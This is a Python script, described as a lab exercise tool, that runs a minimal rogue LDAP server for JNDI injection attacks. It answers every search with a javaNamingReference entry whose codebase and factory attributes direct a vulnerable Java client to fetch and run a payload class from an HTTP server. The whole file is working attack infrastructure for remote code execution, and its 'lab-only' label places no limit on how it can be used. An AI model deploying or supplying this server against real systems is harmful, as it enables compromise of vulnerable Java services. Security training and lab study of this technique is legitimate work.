#!/usr/bin/env python3
"""Lab-only LDAP reference server for the K01 JNDI exercise.

Answers an anonymous bind and any search with one javaNamingReference entry.
The entry points the JNDI client at an HTTP server that hosts the payload class.
It does not implement the full LDAP protocol and is for local, disposable labs.

Usage:
  python3 ldap_reference_server.py --listen 0.0.0.0:1390 \
      --codebase http://HOST:8000/ --factory Exec
"""

import argparse
import socketserver


def tlv(tag: int, content: bytes) -> bytes:
    length = len(content)
    if length < 0x80:
        head = bytes([length])
    else:
        raw = length.to_bytes((length.bit_length() + 7) // 8, "big")
        head = bytes([0x80 | len(raw)]) + raw
    return bytes([tag]) + head + content


def integer(value: int) -> bytes:
    return tlv(0x02, value.to_bytes(max(1, (value.bit_length() + 8) // 8), "big", signed=True))


def octets(text: str) -> bytes:
    return tlv(0x04, text.encode())


def read_tlv(data: bytes, offset: int):
    tag = data[offset]
    length_byte = data[offset + 1]
    offset += 2
    if length_byte & 0x80:
        count = length_byte & 0x7F
        length = int.from_bytes(data[offset:offset + count], "big")
        offset += count
    else:
        length = length_byte
    return tag, data[offset:offset + length], offset + length


def message(message_id: int, op: bytes) -> bytes:
    return tlv(0x30, integer(message_id) + op)


def attribute(name: str, values) -> bytes:
    return tlv(0x30, octets(name) + tlv(0x31, b"".join(octets(v) for v in values)))


class Handler(socketserver.BaseRequestHandler):
    codebase = ""
    factory = ""

    def handle(self):
        buffer = b""
        while True:
            try:
                chunk = self.request.recv(4096)
            except OSError:
                return
            if not chunk:
                return
            buffer += chunk
            while len(buffer) >= 2:
                try:
                    _, body, end = read_tlv(buffer, 0)
                except IndexError:
                    break
                if len(buffer) < end:
                    break
                buffer = buffer[end:]
                if not self.reply(body):
                    return

    def reply(self, body: bytes) -> bool:
        _, id_bytes, rest = read_tlv(body, 0)
        message_id = int.from_bytes(id_bytes, "big")
        op_tag, _, _ = read_tlv(body, len(id_bytes) + 2)
        if op_tag == 0x42:  # UnbindRequest
            return False
        if op_tag == 0x60:  # BindRequest -> BindResponse success
            op = tlv(0x61, tlv(0x0A, b"\x00") + octets("") + octets(""))
            self.request.sendall(message(message_id, op))
            return True
        if op_tag == 0x63:  # SearchRequest -> one reference entry, then done
            entry = tlv(
                0x64,
                octets("k01")
                + tlv(
                    0x30,
                    attribute("javaClassName", ["java.lang.String"])
                    + attribute("javaCodeBase", [self.codebase])
                    + attribute("objectClass", ["javaNamingReference"])
                    + attribute("javaFactory", [self.factory]),
                ),
            )
            done = tlv(0x65, tlv(0x0A, b"\x00") + octets("") + octets(""))
            self.request.sendall(message(message_id, entry) + message(message_id, done))
            return True
        return True


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--listen", default="0.0.0.0:1390")
    parser.add_argument("--codebase", required=True)
    parser.add_argument("--factory", default="Exec")
    args = parser.parse_args()
    host, port = args.listen.rsplit(":", 1)
    Handler.codebase = args.codebase
    Handler.factory = args.factory
    with Server((host, int(port)), Handler) as server:
        print(f"LDAP reference server on {args.listen}; codebase={args.codebase}; factory={args.factory}", flush=True)
        server.serve_forever()


if __name__ == "__main__":
    main()
